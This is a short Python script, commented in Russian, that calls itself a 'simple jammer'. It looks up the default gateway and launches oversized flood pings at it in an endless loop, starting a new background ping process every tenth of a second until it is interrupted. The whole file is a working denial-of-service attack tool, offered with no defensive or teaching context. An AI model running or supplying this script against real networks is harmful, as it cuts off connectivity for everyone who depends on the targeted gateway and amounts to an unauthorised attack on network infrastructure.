#!/usr/bin/env python3
import os
import time

def simple_jammer():
    """Простой глушитель через ping flood"""
    print("[+] Запуск простого глушителя...")
    
    # Flood ping на шлюз по умолчанию
    try:
        # Получаем шлюз
        with os.popen('ip route show default') as f:
            gateway = f.read().split()[2]
        
        print(f"[+] Атакуем шлюз: {gateway}")
        
        # Запускаем ping flood
        while True:
            os.system(f"ping -f -s 65507 {gateway} &")
            time.sleep(0.1)
            
    except KeyboardInterrupt:
        print("[+] Остановка")
        os.system("pkill ping")

# Запуск
simple_jammer()
